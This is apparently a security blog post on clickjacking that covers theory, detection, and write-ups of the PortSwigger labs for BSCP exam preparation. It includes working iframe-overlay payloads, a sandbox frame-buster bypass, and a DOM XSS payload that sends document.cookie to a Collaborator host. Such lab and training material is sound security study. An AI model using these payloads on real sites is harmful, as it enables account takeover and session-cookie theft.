---
title: "Clickjacking"
date: 2026-12-08
draft: false
aliases:
  - /posts/clickjacking/
description: "Theory, testing methodology, bypass techniques and PortSwigger Clickjacking lab write-ups for BSCP exam preparation."
tags:
  - clickjacking
  - web
  - owasp
  - labs
  - bscp
categories:
  - methodology
---

## Description

Clickjacking (also known as UI Redressing) is a vulnerability defined under [CWE-1021](https://cwe.mitre.org/data/definitions/1021.html). It falls under Broken Access Control (A01) in the [OWASP Top 10](https://owasp.org/Top10/). Clickjacking occurs when an attacker tricks a user into clicking on actionable content on a hidden website by clicking on some other content in a decoy website. The attacker incorporates the target website as an iframe layer overlaid on the decoy website, making the iframe transparent so the user cannot see it.

This attack differs from [CSRF](/posts/CSRF/) in that the user is required to perform an action such as a button click, whereas a CSRF attack depends upon forging an entire request without the user's knowledge or input. Protection against CSRF attacks is often provided by the use of a CSRF token, but clickjacking attacks are not mitigated by the CSRF token as a target session is established with content loaded from an authentic website and with all requests happening on-domain.

The testing notes below are based on [HackTricks](https://hacktricks.wiki/en/pentesting-web/clickjacking/index.html), [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Clickjacking), and [PortSwigger](https://portswigger.net/web-security/clickjacking).

## Impact

- **Account takeover** - change the victim's email or password, then reset the account.
- **Unauthorized actions** - delete account, transfer funds, change settings, or perform admin actions.
- **Credential theft** - combine with DOM XSS to steal cookies or capture passwords via fake login forms.
- **Social media manipulation** - boost likes, follows, or shares on platforms.
- **Chained attacks** - combine clickjacking with DOM-based XSS, CSRF, or other client-side vulnerabilities for greater impact.

## Conditions for a Successful Clickjacking

A clickjacking attack only works when the following conditions are met:

| # | Condition | Meaning |
| :-- | :-- | :-- |
| 1 | **Target page is frameable** | The target page does not have `X-Frame-Options: DENY` or `SAMEORIGIN`, or a CSP `frame-ancestors` directive that blocks framing. |
| 2 | **Relevant action exists** | The target page contains an action that causes real damage (delete account, change email, transfer funds, etc.). |
| 3 | **User interaction required** | The action requires a click or keystroke that the attacker can induce through a decoy. |
| 4 | **No effective frame busting** | Client-side frame busting scripts are either absent or can be bypassed (e.g., via `sandbox` attribute). |

## How to Identify Clickjacking (Black Box and Grey Box)

### Black Box

1. **Check framing headers** - Inspect HTTP response headers for `X-Frame-Options` and `Content-Security-Policy` (specifically `frame-ancestors`). If both are absent or misconfigured, the page may be frameable.
2. **Test framing in browser** - Create a simple HTML page with an iframe pointing to the target. If it loads, the page is frameable.
3. **Find sensitive actions** - Identify actions that change state: delete account, change email/password, transfer funds, add admin, etc.
4. **Check for frame busting scripts** - View page source and search for `top.location`, `self != top`, `frameElement`, or `onbeforeunload` handlers.
5. **Test prefilled form parameters** - Check if forms accept GET parameters to prefill data (e.g., `?email=attacker@evil.com`).
6. **Build a PoC** - Use Burp's Clickbandit tool or manually craft CSS overlay to align the target button with a decoy.
7. **Confirm exploit** - Test in browser, then host on exploit server and deliver to victim.

### Grey Box

1. **Review frame protection headers** - Confirm `X-Frame-Options: DENY` or `SAMEORIGIN` and CSP `frame-ancestors 'none'` or `'self'` are implemented.
2. **Analyze frame busting code** - Read the JavaScript that prevents framing. Check if it can be bypassed via `sandbox="allow-forms"` or `allow-scripts`.
3. **Check cookie flags** - Verify session cookies have `SameSite=Lax` or `Strict` (mitigates some clickjacking+CSRF chains).
4. **Review form implementation** - Confirm sensitive forms use POST, have CSRF tokens, and do not accept prefilled data via GET parameters.

## Clickjacking Techniques

The techniques below are collected from [HackTricks](https://hacktricks.wiki/en/pentesting-web/clickjacking/index.html), [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Clickjacking), and [PortSwigger](https://portswigger.net/web-security/clickjacking).

### 1. Basic Clickjacking (UI Redressing)

The attacker creates a transparent iframe overlaying a decoy element. The victim thinks they are clicking the decoy but actually clicks the target action.

```html
<head>
  <style>
    #target_website {
      position: relative;
      width: 128px;
      height: 128px;
      opacity: 0.00001;
      z-index: 2;
    }
    #decoy_website {
      position: absolute;
      width: 300px;
      height: 400px;
      z-index: 1;
    }
  </style>
</head>
<body>
  <div id="decoy_website">
    ...decoy web content here (e.g., "Click to win a prize")...
  </div>
  <iframe id="target_website" src="https://vulnerable-website.com/target-action"></iframe>
</body>
```

**Key CSS properties:**
- `opacity: 0.00001` - makes iframe nearly invisible (Chrome may detect `opacity: 0`)
- `z-index: 2` - places iframe above decoy
- `position: relative/absolute` - enables precise positioning
- `pointer-events: none` (on decoy) - lets clicks pass through to iframe

### 2. Clickjacking with Prefilled Form Input

If the target form accepts GET parameters to prefill data, the attacker can craft a URL with malicious values and overlay the submit button.

```html
<iframe src="https://vulnerable-website.com/my-account?email=attacker@evil.com" 
        style="opacity: 0.00001; position: relative; width: 500px; height: 500px; z-index: 2;"></iframe>
<div style="position: absolute; top: 300px; left: 50px; z-index: 1;">Click me</div>
```

### 3. Bypassing Frame Buster Scripts with `sandbox` Attribute

Frame busting scripts check `top != self` and redirect. The HTML5 `sandbox` attribute can neutralize them by restricting the iframe's capabilities.

```html
<iframe src="https://vulnerable-website.com/my-account?email=attacker@evil.com" 
        sandbox="allow-forms"></iframe>
```

**What `sandbox="allow-forms"` does:**
- Permits form submission inside the iframe
- **Blocks top-level navigation** (`allow-top-navigation` is omitted), so frame buster scripts that try to do `top.location = ...` fail
- Also blocks scripts by default; add `allow-scripts` if the target page requires JavaScript

Other useful sandbox values:
- `sandbox="allow-forms allow-scripts"` - allows forms and scripts but not top navigation
- `sandbox="allow-top-navigation-by-user-activation"` - allows navigation only on user gesture

### 4. Clickjacking Combined with DOM XSS

When a page has both a framing vulnerability and a DOM XSS sink, the attacker can deliver the XSS payload via the iframe URL. The victim's click triggers the XSS.

```html
<iframe src="https://vulnerable-website.com/feedback?name=<img src=1 onerror=print()>&email=test@test.com" 
        style="opacity: 0.00001; position: relative; width: 1000px; height: 10000px; z-index: 2;"></iframe>
<div style="position: absolute; top: 810px; left: 50px; z-index: 1;">CLICK ME</div>
```

### 5. Multistep Clickjacking

For actions requiring multiple clicks (e.g., delete account → confirm), use multiple decoy divs positioned over each step's button.

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 1000px;
    opacity: 0.5; /* Keep visible during development */
    z-index: 2;
  }
  .firstClick {
    position: absolute;
    top: 515px;
    left: 45px;
    z-index: 1;
  }
  .secondClick {
    position: absolute;
    top: 310px;
    left: 200px;
    z-index: 1;
  }
</style>

<div class="firstClick">CLICK ME FIRST</div>
<div class="secondClick">CLICK ME NEXT</div>

<iframe src="https://vulnerable-website.com/my-account"></iframe>
```

### 6. Clickjacking with `onbeforeunload` Evasion

Attackers can defeat frame busting that uses `top.location` by registering an `onbeforeunload` handler that prompts the user to stay, or by automatically canceling navigation via repeated 204 responses.

```html
<script>
  var prevent_bust = 0;
  window.onbeforeunload = function() {
    prevent_bust++;
  };
  setInterval(function() {
    if (prevent_bust > 0) {
      prevent_bust -= 2;
      window.top.location = "https://attacker-site/204.php"; // Returns HTTP 204 No Content
    }
  }, 1);
</script>
<iframe src="https://target-site.com"></iframe>
```

## Bypass Techniques Summary

| Defense | Bypass | Example |
| :-- | :-- | :-- |
| **X-Frame-Options: DENY/SAMEORIGIN** | Not bypassable client-side; requires server misconfiguration | Check if header is missing or set to `ALLOW-FROM` (deprecated) |
| **CSP frame-ancestors 'none'/'self'** | Not bypassable client-side | Check if header is missing or allows attacker's origin |
| **Frame busting script (top.location)** | Use `sandbox="allow-forms"` (omits `allow-top-navigation`) | `<iframe sandbox="allow-forms" src="...">` |
| **Frame busting script (XSS filter)** | Induce false positive in IE/Chrome XSS filter via request param | `?param=<script>if(top!=self)` |
| **SameSite=Lax/Strict cookies** | Clickjacking still works (request is same-origin in iframe); chain with CSRF bypasses | Use `sandbox="allow-forms"` + prefilled GET params |
| **User interaction required** | Social engineering via convincing decoy | "Click to claim prize", "Play game", fake CAPTCHA |

## Tools Usage

- **Burp Suite Professional** - **Clickbandit** tool (right-click request → Engagement tools → Clickbandit). Click the target action in the framed page; Clickbandit generates the HTML/CSS overlay automatically.
- **Burp Repeater** - Test framing headers, prefilled parameters, and frame busting behavior.
- **Browser DevTools** - Inspect `X-Frame-Options` and CSP headers in Network tab; test iframe positioning in Elements tab.
- **Clickjacking Tester** - [machine1337/clickjack](https://github.com/machine1337/clickjack) - automated testing script.
- **Exploit Server (PortSwigger)** - Host the PoC page and deliver to victim. Always **Store** before delivering.

## PortSwigger Clickjacking Labs

### Lab 1: Basic clickjacking with CSRF token protection

**Goal:** Craft HTML that frames the account page and fools the user into deleting their account.

**Analysis:** The account page has a "Delete account" button. The page is frameable (no X-Frame-Options). A CSRF token is present but does not prevent clickjacking because the request originates from the authentic site within the iframe.

**Exploitation:**
1. Use Burp Clickbandit or manually create CSS overlay.
2. Position the invisible iframe so the "Delete account" button aligns with a decoy "Click me" button.
3. Host on exploit server and deliver to victim.

**Payload:**

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 1000px;
    opacity: 0.1; /* Keep at 0.1 for alignment; change to 0.00001 for attack */
    z-index: 2;
  }
  div {
    position: absolute;
    top: 515px;   /* Adjust to align with target button */
    left: 60px;   /* Adjust to align with target button */
    z-index: 1;
  }
</style>

<div>Click me</div>

<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

**BSCP Exam Approach:** In the exam, use Burp Clickbandit to generate the PoC instantly. Right-click the target request → Engagement tools → Clickbandit → click the target button → copy the generated HTML → paste into exploit server → store → deliver to victim. No manual CSS alignment needed.

---

### Lab 2: Clickjacking with form input data prefilled from a URL parameter

**Goal:** Craft HTML that frames the account page and fools the user into updating their email address by clicking a "Click me" decoy.

**Analysis:** The "Update email" form accepts an `email` GET parameter that pre-fills the input. The page is frameable. The attacker can supply a malicious email via the iframe URL and overlay the submit button.

**Exploitation:**
1. Confirm the `?email=` parameter pre-fills the form.
2. Craft iframe URL with attacker's email.
3. Align decoy over the "Update email" button.

**Payload:**

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 1000px;
    opacity: 0.000001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 465px;
    left: 50px;
    z-index: 1;
  }
</style>

<div>CLICK ME</div>

<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=attacker@evil.com"></iframe>
```

**BSCP Exam Approach:** Same as Lab 1. Use Clickbandit on the prefilled URL. The tool captures the form state including prefilled values.

---

### Lab 3: Clickjacking with a frame buster script

**Goal:** Craft HTML that frames the account page and fools the user into changing their email address, despite a frame buster script.

**Analysis:** The page includes a frame buster script that detects framing and attempts to break out (e.g., `if (top != self) top.location = self.location`). The `sandbox="allow-forms"` attribute blocks top-level navigation while allowing form submission.

**Exploitation:**
1. Add `sandbox="allow-forms"` to the iframe.
2. This prevents the frame buster from executing `top.location = ...` because top navigation is not permitted.
3. Form submission still works, so the email change succeeds.

**Payload:**

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 1000px;
    opacity: 0.000001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 465px;
    left: 50px;
    z-index: 1;
  }
</style>

<div>CLICK ME</div>

<iframe sandbox="allow-forms" src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=attacker@evil.com"></iframe>
```

**What `sandbox="allow-forms"` does:** It applies a set of restrictions to the iframe content. By including `allow-forms`, form submission is permitted. By **omitting** `allow-top-navigation`, any attempt by the framed page to navigate the top-level window (the frame buster's primary technique) is blocked by the browser. Scripts are also blocked by default; if the target page requires JavaScript for the form to work, add `allow-scripts`.

---

### Lab 4: Exploiting clickjacking vulnerability to trigger DOM-based XSS

**Goal:** Construct a clickjacking attack that fools the user into clicking a "Click me" button to call the `print()` function via a DOM XSS in the name field.

**Analysis:** The feedback page has a DOM XSS in the `name` parameter (reflected into `document.write` or similar sink). The page is frameable. The attacker combines the XSS payload in the iframe URL with clickjacking to trigger it on click.

**Exploitation:**
1. Craft XSS payload: `<img src=1 onerror=print()>`
2. URL-encode and place in iframe `src` as `name` parameter.
3. Align decoy over the "Submit" or "Print" button.

**Payload:**

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 10000px;
    opacity: 0.000001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 810px;
    left: 50px;
    z-index: 1;
  }
</style>

<div>CLICK ME</div>

<iframe src="https://YOUR-LAB-ID.web-security-academy.net/feedback?name=%3Cimg%20src%3D1%20onerror%3Dprint()%3E&email=test@test.com&subject=test&message=test"></iframe>
```

**BSCP Exam Payload (Cookie Exfiltration):** Replace `print()` with exfiltration:
```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/feedback?name=%3Cimg%20src%3D1%20onerror%3Ddocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fc%3D%27%2Bdocument.cookie%3E&email=test@test.com&subject=test&message=test"></iframe>
```

---

### Lab 5: Multistep clickjacking

**Goal:** Construct an attack that fools the user into clicking the delete account button and the confirmation dialog by clicking "Click me first" and "Click me next" decoys.

**Analysis:** The account deletion requires two steps: click "Delete account" → click "Confirm" in a dialog. Both buttons must be overlaid with separate decoys at different positions.

**Exploitation:**
1. Load the account page in iframe.
2. Position first decoy over "Delete account" button.
3. Position second decoy over where "Confirm" button will appear.
4. Victim clicks first decoy → iframe loads confirmation dialog → second decoy now aligns with confirm button → victim clicks second decoy.

**Payload:**

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 1000px;
    opacity: 0.5; /* Keep visible for alignment; use 0.000001 for attack */
    z-index: 2;
  }
  .firstClick {
    position: absolute;
    top: 515px;
    left: 45px;
    z-index: 1;
  }
  .secondClick {
    position: absolute;
    top: 310px;
    left: 200px;
    z-index: 1;
  }
</style>

<div class="firstClick">CLICK ME FIRST</div>
<div class="secondClick">CLICK ME NEXT</div>

<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

**BSCP Exam Approach:** Use Clickbandit for the first step, then manually adjust the second decoy position based on where the confirmation dialog appears. Alternatively, deliver two separate exploits in sequence (first click triggers navigation to confirmation page, second exploit targets that page).

---

## BSCP Exam Preparation - Clickjacking

> **Reference:** [BreachClub BSCP Clickjacking Labs](https://breachclub.com/labs/bscp#clickjacking), [botesjuan/BSCP-Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study), [DingyShark/BSCP](https://github.com/DingyShark/BurpSuiteCertifiedPractitioner)

### Exam Strategy for Clickjacking

Clickjacking is **rarely a standalone exam objective** but appears as a **delivery mechanism** for other vulnerabilities:
- **Clickjacking + DOM XSS** → Steal cookies, capture passwords, perform actions
- **Clickjacking + CSRF** → Bypass CSRF tokens (request is same-origin in iframe)
- **Clickjacking + SSTI/SSRF** → Chain with server-side vulns via framed admin panels

**Key exam tips:**
1. **Use Clickbandit** - It generates perfect PoCs in seconds. Don't manually write CSS.
2. **Check framing headers first** - `X-Frame-Options`, CSP `frame-ancestors`. If present and correct, move on.
3. **Test `sandbox="allow-forms"`** - If frame buster exists, this is the standard bypass.
4. **Look for prefilled GET params** - `?email=`, `?name=`, `?returnPath=` enable data control.
5. **Combine with DOM XSS** - If you find DOM XSS in a frameable page, clickjacking delivers it without user interaction beyond a click.

### Clickbandit Workflow (Exam Standard)

1. In Burp Proxy/Target, find the request for the target page (e.g., `/my-account`).
2. Right-click → **Engagement tools → Clickbandit**.
3. In the Clickbandit tab, the page loads in an iframe. Click the target button (delete, submit, confirm).
4. Clickbandit auto-calculates positioning and generates HTML.
5. Click **Copy HTML** → paste into exploit server → **Store** → **Deliver to victim**.

**Ready-to-use payloads and quick reference checklist are available in [BSCP Exam Preparation Payloads](/payloads/BSCP_Exam_Preparation/#clickjacking).**

### Common Exam Scenarios

1. **Admin panel is frameable** → Clickjacking to perform admin actions (delete users, change settings).
2. **Feedback/Contact form with DOM XSS** → Clickjacking to trigger XSS and steal victim's session.
3. **Multi-step delete workflow** → Multistep clickjacking or chained exploit server deliveries.
4. **Frame buster present** → `sandbox="allow-forms"` bypass is the expected solution.
5. **No framing possible** → Move on; clickjacking is not the path.